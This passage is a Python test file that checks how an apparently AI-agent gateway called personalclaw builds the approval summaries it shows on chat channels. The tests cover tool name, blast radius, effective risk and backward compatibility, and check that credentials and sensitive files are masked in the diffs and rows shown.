"""The approval brief over the core↔channel seam.

What these tests hold down, in priority order:

1. **The CALL SITE.** A real ``_interactive_approval`` callback, driven end to end,
   hands the channel an event whose payload carries the brief (tool + blast-radius
   line). Asserting a composer returns a dict would prove nothing about the seam.
2. **ADDITIVE.** A channel written against the ORIGINAL signature — explicit
   keyword-only params, no ``**kwargs``, no knowledge of the brief — still gets
   called and still decides. Pre-existing ``tool_meta`` keys survive. Each of these
   rails carries a vacuity assertion proving it reds under the change it forbids.
3. **One vocabulary, two languages.** The facet words and their render order are parsed
   out of ``web/src/pages/chat/approvalMeta.ts`` and compared to this module's, so the phone
   brief and the dashboard chips cannot drift. The radius itself is composed only here.
4. **The honesty contract** — every boolean a positive claim, ``None`` when nothing
   was established, ``readOnly`` never over an established write.
"""

from __future__ import annotations

import re
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

from personalclaw.approval_brief import (
    APPROVAL_BRIEF_META_KEY,
    BLAST_RADIUS_FACET_ORDER,
    FACET_COPY,
    WRITE_HINTS,
    attach_approval_brief,
    blast_radius_line,
    compose_approval_brief,
    derive_blast_radius,
    established_facets,
)
from personalclaw.llm_helpers import LLMEvent

_TS_SOURCE = Path(__file__).resolve().parents[1] / "web/src/pages/chat/approvalMeta.ts"


@pytest.fixture(autouse=True)
def _isolated_home(tmp_path, monkeypatch):
    """Redirect the home for every test in this module.

    ``_interactive_approval`` emits SEL audit rows on the not-auto-approved path, and
    SEL writes under the home. ``PERSONALCLAW_HOME`` is the lever that actually works
    here (read per call, cached nowhere) — patching ``config.loader.config_dir`` misses
    stores that bound it at import. The binding is asserted, not assumed: a redirect
    that silently failed would let this module write to the owner's real
    ``~/.personalclaw``.
    """
    home = tmp_path / "home"
    home.mkdir()
    monkeypatch.setenv("PERSONALCLAW_HOME", str(home))
    from personalclaw.config.loader import config_dir

    assert str(config_dir()).startswith(
        str(home)
    ), f"PERSONALCLAW_HOME redirect did not bind: config_dir()={config_dir()}"
    yield home


@pytest.fixture(autouse=True)
def _the_channel_knows_its_owner(monkeypatch):
    """The owner the harness's channel reaches, under the key ``_owner_id`` is read from.

    A channel asks an approval only of an owner it knows (``channel_delivery.approval_delivery``
    passes over one with no owner id), and in the gateway both come from the shared owner key.
    """
    monkeypatch.setenv("PERSONALCLAW_OWNER_ID", "U000")


def _make_gateway():
    """The core approval harness, mirroring ``tests/test_approval_threading.py``."""
    from personalclaw.gateway import GatewayOrchestrator

    gateway = GatewayOrchestrator.__new__(GatewayOrchestrator)
    gateway.sessions = MagicMock()
    gateway.sessions.get_pid = MagicMock(return_value=None)
    gateway._channel_delivery = MagicMock()
    gateway._channel_delivery.inner.request_approval = AsyncMock(return_value=True)
    gateway.dashboard_state = MagicMock()
    gateway.dashboard_state.is_yolo_active.return_value = False
    gateway.dashboard_state._sessions = {}
    gateway.dashboard_state.request_approval = AsyncMock(return_value=True)
    gateway.dashboard_state.resolve_approval = MagicMock()
    gateway._owner_id = "U000"
    gateway._cfg = MagicMock()
    gateway._cfg.agent.max_subagents = 4
    gateway.sessions.get_channel = MagicMock(return_value=None)
    gateway.sessions.get_thread = MagicMock(return_value=None)
    gateway._approval_mode = None
    return gateway


def _event(title: str, **kw) -> LLMEvent:
    """A call a channel's prompt may answer: one of PersonalClaw's own, classified (it declares
    neither a send nor spending), unless the test says otherwise. A call that asks a second
    confirmation is never put to a channel (`test_a_channel_never_answers_a_call_that_asks_twice`).
    """
    kw.setdefault("consequences", ())
    return LLMEvent(kind="permission_request", request_id="req1", title=title, **kw)


async def _drive(gateway, event) -> bool:
    """Run the real approval callback once, through the channel branch: whether it approved.

    The callback answers with a decision (`approval_grants.ToolDecision`: what was decided, and
    by whom); these rails are about what the channel was handed, so they read only its yes or no."""
    with patch("personalclaw.trust_mode.is_yolo_active", return_value=False):
        approve_fn = gateway._interactive_approval("subagent")
        return (await approve_fn(event, "1775113012.860459")).approved


# ── 1. The call site ─────────────────────────────────────────────────────────────


class TestCallSiteCarriesTheBrief:
    """The brief reaches the channel through a real request_approval call."""

    @pytest.mark.asyncio
    async def test_channel_payload_carries_tool_and_blast_radius_line(self) -> None:
        """Acceptance criteria: tool + blast-radius line arrive on the request_approval payload."""
        gateway = _make_gateway()
        assert await _drive(gateway, _event("web_fetch")) is True

        gateway._channel_delivery.inner.request_approval.assert_awaited_once()
        delivered = gateway._channel_delivery.inner.request_approval.call_args.args[0]
        brief = delivered.tool_meta[APPROVAL_BRIEF_META_KEY]

        assert brief["tool"] == "web_fetch"
        assert brief["blastRadiusLine"] == "uses the network"
        assert brief["blastRadius"]["network"] is True

    @pytest.mark.asyncio
    async def test_channel_payload_carries_the_effective_risk(self) -> None:
        """`risk` is the EFFECTIVE per-invocation risk, not the DECLARED risk_level.

        A read-only `bash` call is declared destructive and resolves to safe. The
        channel never had that resolution before; the dashboard already showed it.
        """
        gateway = _make_gateway()
        event = _event(
            "bash",
            tool_kind="execute",
            risk_level="destructive",
            tool_input={"command": "ls -la"},
        )
        assert await _drive(gateway, event) is True

        delivered = gateway._channel_delivery.inner.request_approval.call_args.args[0]
        brief = delivered.tool_meta[APPROVAL_BRIEF_META_KEY]
        assert event.risk_level == "destructive"  # the declaration is untouched
        assert brief["risk"] == "safe"  # …and the brief carries the resolution
        # The command's facets, not the tool name's: a read-only command only reads.
        assert brief["blastRadius"] == {
            "writes": False,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": True,
        }
        assert brief["blastRadiusLine"] == "reads only"

    @pytest.mark.asyncio
    async def test_a_mutating_command_does_not_claim_read_only(self) -> None:
        """The screening verdict that was left unwired now reaches the brief. A write inside the
        folder, since a delete asks once more and is never put to a channel."""
        gateway = _make_gateway()
        event = _event(
            "bash",
            tool_kind="execute",
            risk_level="destructive",
            tool_input={"command": "echo done > notes.txt"},
        )
        assert await _drive(gateway, event) is True

        delivered = gateway._channel_delivery.inner.request_approval.call_args.args[0]
        brief = delivered.tool_meta[APPROVAL_BRIEF_META_KEY]
        assert brief["blastRadius"]["readOnly"] is False
        assert brief["blastRadius"]["writes"] is True

    @pytest.mark.asyncio
    async def test_nothing_established_ships_no_blast_radius_at_all(self) -> None:
        """An unrecognizable tool name yields a brief with NO blast-radius keys.

        Not an all-false object: on a phone that renders as "no writes, no network, no
        shell, not read-only" — a confident all-clear from zero evidence.
        """
        gateway = _make_gateway()
        assert await _drive(gateway, _event("frobnicate_xyzzy")) is True

        delivered = gateway._channel_delivery.inner.request_approval.call_args.args[0]
        brief = delivered.tool_meta[APPROVAL_BRIEF_META_KEY]
        assert brief["tool"] == "frobnicate_xyzzy"
        assert "blastRadius" not in brief
        assert "blastRadiusLine" not in brief

    @pytest.mark.asyncio
    async def test_dashboard_fallback_gets_no_brief_argument(self) -> None:
        """The dashboard remains the rich surface — its call is unchanged.

        With no channel registered nothing is stamped onto the dashboard's arguments:
        the brief is a compact summary for a surface with no room, and the dashboard
        composes its own richer view.
        """
        gateway = _make_gateway()
        gateway._channel_delivery = None
        assert await _drive(gateway, _event("web_fetch")) is True

        gateway.dashboard_state.request_approval.assert_awaited_once()
        kwargs = gateway.dashboard_state.request_approval.call_args.kwargs
        assert APPROVAL_BRIEF_META_KEY not in kwargs
        # The tool's server labels travel with it, so the registry's radius can show them, and
        # so does who asked for the work when the owner did not, so its card can name them, and
        # the folder the call runs in, so its card can say when it would delete that folder, and
        # the second confirmation an Approve asks, worked out here from what the tool declares,
        # so the registry keeps the decision this callback routed by.
        assert set(kwargs) == {
            "tool_input",
            "tool_purpose",
            "session",
            "trigger",
            "risk_level",
            "tool_kind",
            "annotations",
            "asked_for",
            "cwd",
            "confirms",
        }
        assert kwargs["asked_for"] == "", "her own background work names nobody"


# ── 2. Additive, with vacuity proofs ────────────────────────────────────────────


class _OldShapedChannel:
    """A channel written against the signature that shipped BEFORE this change.

    Deliberately no ``**kwargs`` and no knowledge of the brief. If core ever grows the
    seam by passing a new argument, calling this raises TypeError — which is exactly
    what the vacuity test below demonstrates.
    """

    def __init__(self) -> None:
        self.calls = 0
        self.saw_tool_meta: dict | None = None

    async def request_approval(
        self,
        event,
        *,
        source: str,
        parent_session_key: str = "",
        sessions=None,
        on_prompted=None,
    ):
        self.calls += 1
        self.saw_tool_meta = dict(getattr(event, "tool_meta", {}) or {})
        return True


class TestAdditiveOnly:
    @pytest.mark.asyncio
    async def test_old_shaped_consumer_still_works_unchanged(self) -> None:
        """An old-shaped channel is still called and its decision still stands."""
        gateway = _make_gateway()
        channel = _OldShapedChannel()
        gateway._channel_delivery = channel

        assert await _drive(gateway, _event("web_fetch")) is True
        assert channel.calls == 1
        # It CAN see the brief if it looks — it simply does not have to.
        assert APPROVAL_BRIEF_META_KEY in (channel.saw_tool_meta or {})

    @pytest.mark.asyncio
    async def test_vacuity_old_shaped_consumer_reds_on_a_new_argument(self) -> None:
        """VACUITY PROOF for the rail above.

        The rail is only meaningful if that signature is genuinely sensitive to a
        widened seam. Passing the brief as a new keyword — the obvious alternative
        implementation of this change — raises TypeError, so the rail above is not
        vacuously green.
        """
        channel = _OldShapedChannel()
        with pytest.raises(TypeError):
            await channel.request_approval(
                _event("web_fetch"),
                source="subagent",
                brief={"tool": "web_fetch"},  # the shape this change deliberately avoids
            )
        assert channel.calls == 0

    @pytest.mark.asyncio
    async def test_preexisting_tool_meta_keys_survive(self) -> None:
        """The brief is added BESIDE existing meta, never in place of it."""
        gateway = _make_gateway()
        event = _event("web_fetch", tool_meta={"ok": False, "content_type": "text/plain"})
        assert await _drive(gateway, event) is True

        delivered = gateway._channel_delivery.inner.request_approval.call_args.args[0]
        assert delivered.tool_meta["ok"] is False
        assert delivered.tool_meta["content_type"] == "text/plain"
        assert APPROVAL_BRIEF_META_KEY in delivered.tool_meta

    def test_vacuity_replacing_tool_meta_would_red_that_rail(self) -> None:
        """VACUITY PROOF: the surviving-keys rail reds if the stamp replaced the dict."""
        original = {"ok": False, "content_type": "text/plain"}
        event = _event("web_fetch", tool_meta=dict(original))

        # What `attach_approval_brief` actually does: one added key.
        assert attach_approval_brief(event) is not None
        assert dict(event.tool_meta, **{APPROVAL_BRIEF_META_KEY: None}) != original
        for key, value in original.items():
            assert event.tool_meta[key] == value

        # What a REPLACING implementation would do — the rail above would fail.
        replaced = _event("web_fetch", tool_meta=dict(original))
        replaced.tool_meta = {APPROVAL_BRIEF_META_KEY: compose_approval_brief(replaced)}
        for key in original:
            assert key not in replaced.tool_meta

    def test_no_field_on_the_event_is_rewritten(self) -> None:
        """Every other event field is byte-identical after the stamp."""
        import dataclasses

        event = _event("bash", tool_kind="execute", risk_level="destructive")
        before = {
            f.name: getattr(event, f.name)
            for f in dataclasses.fields(event)
            if f.name != "tool_meta"
        }
        attach_approval_brief(event)
        after = {
            f.name: getattr(event, f.name)
            for f in dataclasses.fields(event)
            if f.name != "tool_meta"
        }
        assert before == after

    def test_an_event_that_cannot_carry_meta_is_left_alone(self) -> None:
        """No dict ``tool_meta`` → nothing stamped, nothing raised."""

        class Bare:
            title = "web_fetch"

        assert attach_approval_brief(Bare()) is None

    def test_an_event_with_no_tool_identity_gets_no_brief(self) -> None:
        assert compose_approval_brief(_event("")) is None


# ── 3. One vocabulary, two languages ───────────────────────────────────────────


def _ts_text() -> str:
    assert _TS_SOURCE.is_file(), f"the approval-brief TS module moved: {_TS_SOURCE}"
    return _TS_SOURCE.read_text(encoding="utf-8")


def _ts_string_array(name: str) -> list[str]:
    """Pull a `const NAME ... = [ 'a', 'b' ]` string array out of the TypeScript."""
    match = re.search(rf"const {name}\b[^=]*=\s*\[(.*?)\]", _ts_text(), re.DOTALL)
    assert match, f"could not find {name} in {_TS_SOURCE.name}"
    return re.findall(r"'([^']*)'", match.group(1))


def _ts_facet_copy() -> dict[str, dict[str, str]]:
    block = re.search(r"const FACET_COPY\b.*?\n\}", _ts_text(), re.DOTALL)
    assert block, "could not find FACET_COPY"
    found = re.findall(
        r"(\w+):\s*\{\s*label:\s*'([^']*)',\s*detail:\s*'([^']*)'\s*\}", block.group(0)
    )
    return {k: {"label": label, "detail": detail} for k, label, detail in found}


class TestOneVocabularyAcrossLanguages:
    """The channel brief and the dashboard chips must say the same words.

    The words live beside the decoder in the TypeScript so the dashboard's surfaces cannot
    invent their own. The channel brief is composed in Python, so the agreement is enforced
    here instead of by a compiler.
    """

    def test_the_parser_is_not_vacuous(self) -> None:
        """VACUITY PROOF for every comparison below.

        A regex that matched nothing would make each equality trivially compare two empties
        and pass. Pin the sizes first.
        """
        assert len(_ts_facet_copy()) == 5
        assert len(_ts_string_array("BLAST_RADIUS_FACET_ORDER")) == 5

    def test_the_frontend_derives_no_radius_of_its_own(self) -> None:
        """The radius is composed here, from the call's reading; the TypeScript only renders
        it. A second derivation from tool names is how the card and the channel disagreed."""
        source = _ts_text()
        for derivation in ("SHELL_HINTS", "WRITE_HINTS", "deriveBlastRadius"):
            assert derivation not in source

    def test_facet_words_are_the_frontends_verbatim(self) -> None:
        assert _ts_facet_copy() == FACET_COPY

    def test_render_order_agrees_with_the_frontend(self) -> None:
        assert _ts_string_array("BLAST_RADIUS_FACET_ORDER") == list(BLAST_RADIUS_FACET_ORDER)

    def test_every_facet_has_words(self) -> None:
        """A fifth facet cannot be silently dropped from the brief."""
        assert set(BLAST_RADIUS_FACET_ORDER) == set(FACET_COPY)

    def test_no_list_names_a_read(self) -> None:
        """The hints DESCRIBE a change; neither language keeps a list of read-shaped words,
        because a name is never evidence that a call only reads."""
        assert "READ_VERB_HINTS" not in _TS_SOURCE.read_text(encoding="utf-8")
        import personalclaw.approval_brief as brief

        assert not hasattr(brief, "READ_VERB_HINTS")
        # Re-homed to another facet, so they must NOT also mean "writes".
        for rehomed in ("exec", "spawn", "delete", "remove", "run"):
            assert rehomed not in WRITE_HINTS


# ── 4. The honesty contract ────────────────────────────────────────────────────


class TestHonestyContract:
    def test_nothing_established_returns_none_not_all_false(self) -> None:
        assert derive_blast_radius("frobnicate_xyzzy") is None

    def test_an_established_write_never_claims_read_only(self) -> None:
        """A name can describe a change, never establish a read: a tool labelled read-only
        whose name says it writes is shown as the write it may be."""
        radius = derive_blast_radius("file_write", risk="safe")
        assert radius == {
            "writes": True,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": False,
        }

    def test_a_change_never_claims_read_only(self) -> None:
        radius = derive_blast_radius("file_write", risk="caution")
        assert radius == {
            "writes": True,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": False,
        }

    def test_a_commands_effects_decide_its_facets_not_the_tool_name(self) -> None:
        """`bash` names a shell; what is established is what its command does."""
        from personalclaw.command_effects import command_effects

        read = derive_blast_radius("bash", risk="safe", effects=command_effects("ls -la"))
        assert read == {
            "writes": False,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": True,
        }
        write = derive_blast_radius(
            "bash", risk="caution", effects=command_effects("echo x > notes.txt")
        )
        assert write == {
            "writes": True,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": False,
        }
        unread = derive_blast_radius(
            "bash", risk="unchecked", effects=command_effects("python script.py")
        )
        assert unread == {
            "writes": False,
            "network": False,
            "shell": True,
            "saysReadOnly": False,
            "readOnly": False,
        }

    def test_an_unknown_risk_level_is_no_evidence(self) -> None:
        assert derive_blast_radius("do_thing", risk="apocalyptic") is None

    def test_a_name_never_establishes_a_read(self) -> None:
        """`calendar_list` sounds like a read. Only a declaration makes one: without it the
        brief establishes nothing; with it, it is a read."""
        assert derive_blast_radius("calendar_list") is None
        assert derive_blast_radius("calendar_list", risk="safe") == {
            "writes": False,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": True,
        }

    def test_a_destructive_verb_describes_a_write(self) -> None:
        radius = derive_blast_radius("memory_forget", risk="destructive")
        assert radius is not None and radius["writes"] is True
        assert radius["readOnly"] is False

    def test_an_mcp_prefix_is_stripped_before_matching(self) -> None:
        radius = derive_blast_radius("mcp/some-server/web_fetch")
        assert radius is not None and radius["network"] is True

    def test_established_facets_shows_only_positives(self) -> None:
        facets = established_facets(
            {
                "writes": True,
                "network": False,
                "shell": True,
                "saysReadOnly": False,
                "readOnly": False,
            }
        )
        assert [f["key"] for f in facets] == ["writes", "shell"]

    def test_established_facets_of_nothing_is_empty(self) -> None:
        assert established_facets(None) == []

    def test_the_line_is_empty_when_nothing_is_established(self) -> None:
        assert blast_radius_line(None) == ""

    def test_the_line_follows_the_declared_render_order(self) -> None:
        line = blast_radius_line(
            {
                "writes": True,
                "network": True,
                "shell": True,
                "saysReadOnly": False,
                "readOnly": False,
            }
        )
        assert line == "writes files, runs a command, uses the network"

    def test_an_unrecognized_tool_never_claims_reads_only(self) -> None:
        """The trap this change fell into once, kept shut.

        ``classify_invocation``'s name-fallback branch answers READ_ONLY for any name
        with no mutating hint. Wiring it in as a "screening verdict" made EVERY unknown
        tool arrive on the phone claiming "reads only" — a positive claim from zero
        evidence. The brief now takes only the effective risk, which floors an unknown
        name at ``caution``.
        """
        for unknown in ("frobnicate_xyzzy", "quux", "mcp/server/do_thing"):
            brief = compose_approval_brief(_event(unknown))
            assert brief is not None
            assert brief["risk"] == "caution", unknown
            assert "blastRadius" not in brief, unknown
            assert "blastRadiusLine" not in brief, unknown

    def test_a_read_word_inside_a_name_claims_no_read(self) -> None:
        """The documented defect this module carried, inverted as its note asked: ``widget``
        contains ``get``, and a read-verb list checked first made ``artifact_widget_create``
        read "reads only" on every surface. With no read-shaped list at all, a change is
        described as the change its name suggests, and nothing claims a read."""
        assert derive_blast_radius("artifact_widget_create", risk="caution") == {
            "writes": True,
            "network": False,
            "shell": False,
            "saysReadOnly": False,
            "readOnly": False,
        }
        assert derive_blast_radius("task_list_create", risk="caution")["readOnly"] is False

    def test_the_composer_never_inspects_a_command_string(self) -> None:
        """Screening stays owned by task_modes — this module re-implements none of it.

        Checked over the parsed IDENTIFIERS, not the text: the module's own prose names
        ``is_read_only_bash`` while explaining who owns it, and a text scan reads
        comments (which is how this rail was vacuous on its first draft).
        """
        import ast

        source = Path(__file__).resolve().parents[1] / "src/personalclaw/approval_brief.py"
        tree = ast.parse(source.read_text(encoding="utf-8"))
        referenced = {node.id for node in ast.walk(tree) if isinstance(node, ast.Name)} | {
            node.attr for node in ast.walk(tree) if isinstance(node, ast.Attribute)
        }
        for owned_elsewhere in (
            "is_read_only_bash",
            "extract_bash_command",
            "classify_invocation",
            "command_effects",
        ):
            assert owned_elsewhere not in referenced
        # Vacuity: the walk really does see this module's identifiers.
        assert "resolve_effective_risk" in referenced
        assert "read_call" in referenced


# ── The action in words, and why it asks (#4065) ──────────────────────────────────────────────


def _action(tool: str, args: object = None, *, kind: str = "", cwd: str = "", **kw):
    from personalclaw.approval_brief import compose_action

    return compose_action(tool, kind, {} if args is None else args, cwd=cwd, **kw)


def _rows(action: dict) -> dict[str, str]:
    return {row["label"]: row["value"] for row in action["rows"]}


def test_each_family_composes_its_sentence_and_rows(tmp_path: Path) -> None:
    cwd = str(tmp_path / "app")
    (tmp_path / "app").mkdir()
    (tmp_path / "app" / "a.py").write_text("x = 1\n")
    home = str(Path.home())
    # read: a file, and files in a folder.
    read = _action("read_file", {"path": "a.py"}, cwd=cwd)
    assert read["sentence"] == "Read a.py?"
    assert _rows(read)["File"] == "a.py"
    listed = _action("list_dir", {"path": "src"}, cwd=cwd)
    assert listed["sentence"] == "Read files in src?" and _rows(listed) == {"Folder": "src"}
    # edit: change, create, and many files.
    changed = _action("edit_file", {"path": "a.py", "old_str": "1", "new_str": "2"}, cwd=cwd)
    assert changed["sentence"] == "Change a.py?"
    assert _rows(changed)["File"] == "a.py"
    assert changed["change"]["files"] == [{"path": "a.py", "kind": "edit"}]
    assert changed["change"]["diff_kind"] == "unified"
    assert "-x = 1" in changed["change"]["diff"] and "+x = 2" in changed["change"]["diff"]
    created = _action("write_file", {"path": "b.py", "content": "y\n"}, cwd=cwd)
    assert created["sentence"] == "Create b.py?"
    many = _action("Edit", kind="edit", cwd=cwd, named_files=(f"{cwd}/a.py", f"{cwd}/c.py"))
    assert many["sentence"] == "Change 2 files?" and _rows(many)["Files"] == "a.py, c.py"
    deleted = _action("Delete", kind="delete", cwd=cwd, named_files=(f"{cwd}/a.py",))
    assert deleted["sentence"] == "Delete a.py?"
    # command: the command, where it runs and the hosts it names.
    ran = _action("bash", {"command": "curl -s https://example.org/x | head"}, cwd="/srv/app")
    assert ran["sentence"] == "Run a command in /srv/app?"
    assert _rows(ran) == {
        "Command": "curl -s https://example.org/x | head",
        "Working folder": "/srv/app",
        "Reaches": "example.org",
    }
    in_home = _action("bash", {"command": "ls"}, cwd=f"{home}/code/app")
    assert in_home["sentence"] == "Run a command in ~/code/app?"
    # search, fetch, delegate, send.
    searched = _action("knowledge_search", {"query": "tax forms"})
    assert searched["sentence"] == "Search your knowledge for “tax forms”?"
    assert _rows(searched) == {"Query": "tax forms", "Where": "your knowledge"}
    fetched = _action("Fetch", {"url": "https://docs.example.org/a?b=1"}, kind="fetch")
    assert fetched["sentence"] == "Fetch a page from docs.example.org?"
    assert _rows(fetched) == {"URL": "https://docs.example.org/a?b=1", "Host": "docs.example.org"}
    helper = _action("subagent_run", {"agent": "researcher", "task": "find the tax forms"})
    assert helper["sentence"] == "Start researcher?"
    assert _rows(helper) == {"Agent": "researcher", "Task": "find the tax forms"}
    helpers = _action("subagent_run", {"tasks": [{"task": "a"}, {"task": "b"}, {"task": "c"}]})
    assert helpers["sentence"] == "Start 3 helpers?"
    told = _action("notify", {"text": "The build is green."})
    assert told["sentence"] == "Send you a message?"
    assert _rows(told) == {"Recipient": "You", "Message": "The build is green."}
    # other: a tool by name, an MCP tool on its server, at most six arguments.
    used = _action("mcp__notes__list_items", {f"k{i}": i for i in range(9)})
    assert used["sentence"] == "Use list_items on notes?"
    assert list(_rows(used)) == ["k0", "k1", "k2", "k3", "k4", "k5"]
    assert _action("artifact_save", {"name": "plan"})["sentence"] == "Use artifact_save?"
    # Only edit carries a change.
    assert "change" not in ran and "change" not in read


def test_a_long_value_is_cut_at_a_word() -> None:
    task = "find " + "every tax form from last year " * 8
    value = _rows(_action("subagent_run", {"agent": "a", "task": task}))["Task"]
    assert len(value) <= 120 and value.endswith("…")
    assert task.startswith(value[:-1]) and task[len(value) - 1] == " "


def test_a_long_path_is_shown_whole() -> None:
    """A path cut short names no file: the folder and file rows keep every part of it."""
    folder = "/srv/" + "/".join(f"deep-folder-{i}" for i in range(12))
    rows = _rows(_action("bash", {"command": "ls"}, cwd=folder))
    assert rows["Working folder"] == folder and len(folder) > 120


def test_the_diff_is_capped_and_masked(tmp_path: Path) -> None:
    secret = "AKIAIOSFODNN7EXAMPLE"
    content = "".join(f"line {i}\n" for i in range(600)) + f"key = {secret}\n"
    (tmp_path / "big.txt").write_text("old\n")
    action = _action("write_file", {"path": "big.txt", "content": content}, cwd=str(tmp_path))
    change = action["change"]
    assert change["truncated"] is True
    lines = change["diff"].split("\n")
    assert len(lines) == 401 and lines[-1].endswith("more lines")
    # The secret, past the cap here, is masked wherever it lands.
    near = _action(
        "write_file", {"path": "big.txt", "content": f"key = {secret}\n"}, cwd=str(tmp_path)
    )
    assert secret not in near["change"]["diff"] and "key = " in near["change"]["diff"]
    assert secret not in str(_action("bash", {"command": f"echo {secret}"}))


def test_a_sensitive_file_shows_no_contents(tmp_path: Path) -> None:
    (tmp_path / ".env").write_text("TOKEN=old\n")
    action = _action(
        "edit_file", {"path": ".env", "old_str": "old", "new_str": "new"}, cwd=str(tmp_path)
    )
    assert action["sentence"] == "Change .env?"
    assert _rows(action)["Contents"] == "not shown (a sensitive file)"
    assert action["change"]["files"] == [{"path": ".env", "kind": "edit"}]
    assert action["change"]["diff"] == "" and "TOKEN" not in str(action)
    # Declared by an agent CLI, the same.
    declared = _action(
        "Edit .env",
        kind="edit",
        cwd=str(tmp_path),
        declared_change={"path": f"{tmp_path}/.env", "before": "TOKEN=old", "after": "TOKEN=new"},
    )
    assert declared["change"]["diff"] == "" and "TOKEN" not in str(declared)


def test_an_agent_cli_edit_without_a_diff_lists_its_files(tmp_path: Path) -> None:
    cwd = str(tmp_path)
    listed = _action(
        "Edit files",
        '{"edits": 2}',
        kind="edit",
        cwd=cwd,
        named_files=(f"{cwd}/a.py", f"{cwd}/b.py"),
    )
    assert listed["change"] == {
        "files": [{"path": "a.py", "kind": "edit"}, {"path": "b.py", "kind": "edit"}],
        "diff": "",
        "diff_kind": "unified",
        "truncated": False,
    }
    # With the diff it declared, that diff.
    shown = _action(
        "Edit a.py",
        kind="edit",
        cwd=cwd,
        declared_change={"path": f"{cwd}/a.py", "before": "a\n", "after": "b\n"},
    )
    assert shown["sentence"] == "Change a.py?"
    assert "-a" in shown["change"]["diff"] and "+b" in shown["change"]["diff"]


def test_why_asked_names_the_deciding_reason(monkeypatch) -> None:
    from personalclaw import approval_decision, approval_grants, run_bounds
    from personalclaw.approval_brief import compose_why_asked

    ceiling = compose_why_asked(approval_decision.ASKS_CEILING)
    assert ceiling == {
        "sentence": approval_grants.refusal_sentence(),
        "where": "#/settings/security#operator-ceiling",
    }
    app = compose_why_asked(approval_decision.ASKS_APP_CONVERSATION, app="Budget")
    assert app["sentence"].startswith("This conversation belongs to Budget") and app["where"] == ""
    nothing = compose_why_asked(approval_decision.ASKS_NO_GRANT)
    assert nothing == {"sentence": "Nothing set for this chat answers this call.", "where": ""}
    assert compose_why_asked("a word nobody decides") == nothing
    # The gate's word, from the grants it tried, read as `decide` reads them.
    event = _event("bash", tool_input={"command": "ls"})
    tried = [(approval_grants.TRUST, approval_grants.LEVEL_AUTO)]

    def word(**kw):
        return approval_grants.asks_because_of(
            event, session_key="s", cwd="/tmp", tried=kw.pop("tried", tried), **kw
        )

    monkeypatch.setattr(approval_grants, "stands", lambda *a, **k: True)
    assert word(tried=[]) == approval_decision.ASKS_NO_GRANT
    assert word(app_conversation="Budget") == approval_decision.ASKS_APP_CONVERSATION
    someone = {"kind": "contact", "id": "c1", "name": "Sam"}
    monkeypatch.setattr(approval_grants, "someone_else", lambda g, a=None: dict(a or {}))
    assert word(asked_by=someone) == approval_decision.ASKS_SOMEONE_ELSE
    monkeypatch.setattr(approval_grants, "someone_else", lambda g, a=None: {})
    monkeypatch.setattr(approval_grants, "stands", lambda *a, **k: False)
    assert word() == approval_decision.ASKS_CEILING
    monkeypatch.setattr(run_bounds, "put_to_a_person", lambda *a, **k: True)
    assert word() == approval_decision.ASKS_PROTECTED


def test_the_action_rides_every_brief(tmp_path: Path) -> None:
    """Composed from the event for a channel; carried from the entry the dashboard registered."""
    from personalclaw.approval_brief import entry_approval_brief

    brief = compose_approval_brief(
        _event("bash", tool_input={"command": "ls"}), asked_by={}, cwd=str(tmp_path)
    )
    assert brief["action"]["sentence"].startswith("Run a command in ")
    assert brief["why_asked"] == {
        "sentence": "Nothing set for this chat answers this call.",
        "where": "",
    }
    entry = {
        "tool": "bash",
        "tool_input": "{}",
        "action": brief["action"],
        "why_asked": brief["why_asked"],
    }
    assert entry_approval_brief(entry)["action"] == brief["action"]
    assert entry_approval_brief(entry)["why_asked"] == brief["why_asked"]
    # An entry registered before it carried one has none to show, rather than a made-up one.
    assert "action" not in entry_approval_brief({"tool": "bash", "tool_input": "{}"})


# ── Every word is the masked input's (#4065, the review's rows) ───────────────────────────────

#: Argument names a credential goes by, each masked by the input's mask with its key in view.
CREDENTIAL_KEYS = (
    "api_key",
    "apikey",
    "apiKey",
    "client_secret",
    "secret_key",
    "access_token",
    "password",
    "passwd",
    "x-api-key",
    "private_key",
    "aws_secret_access_key",
    "refresh_token",
)
#: A value the mask hides only beside one of those names.
KEYED = "abc123xyz789qwe"
#: A value the mask hides wherever it is: a token by its shape.
SHAPED = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"


def _drawn_keys(n: int = 48) -> list[str]:
    """Credential-like argument names drawn (seeded) from stems, prefixes and spellings, with the
    fixed ones: snake, kebab, camel, Pascal and upper case."""
    import random

    stems = (
        "api_key",
        "secret",
        "token",
        "password",
        "passwd",
        "private_key",
        "client_secret",
        "access_key",
        "auth_token",
        "secret_key",
        "refresh_token",
        "session_token",
        "access_token",
        "credentials",
    )
    prefixes = ("", "github", "db", "stripe", "aws", "x", "my", "openai", "slack")

    def spelled(prefix: str, stem: str, style: str) -> str:
        words = ([prefix] if prefix else []) + stem.split("_")
        return {
            "snake": "_".join(words),
            "kebab": "-".join(words),
            "camel": words[0] + "".join(w.title() for w in words[1:]),
            "pascal": "".join(w.title() for w in words),
            "upper": "_".join(words).upper(),
        }[style]

    rng = random.Random(4065)
    styles = ("snake", "kebab", "camel", "pascal", "upper")
    drawn = {spelled(rng.choice(prefixes), rng.choice(stems), rng.choice(styles)) for _ in range(n)}
    return sorted(drawn | set(CREDENTIAL_KEYS))


class _Planted:
    """Unique values to plant, each one the mask leaves alone on its own: hidden only by where it
    sits, its key in view."""

    def __init__(self) -> None:
        self.values: dict[str, str] = {}

    def __call__(self, where: str) -> str:
        from personalclaw.security import redact_field

        value = f"q7x9z3k8m2v{len(self.values):03d}w"
        assert redact_field(value) == value, "premise: the value alone is not masked"
        self.values[where] = value
        return value

    def shaped(self, where: str) -> str:
        """A value the mask hides by its shape alone (an access key id, in the AWS documentation's
        example form), in capitals: a reader that lowercases it would slip it past a mask that
        reads case."""
        from personalclaw.security import redact_field

        value = "AKIAIOSFODNN7EXAMPLE".replace("NN7", f"{len(self.values):03d}")
        assert redact_field(value) != value, "premise: the value is masked by its shape"
        self.values[where] = value
        return value


def _family_inputs(planted: _Planted) -> dict[str, tuple[str, str, dict, str]]:
    """For each family, a call whose input carries drawn credential-named values at its top level
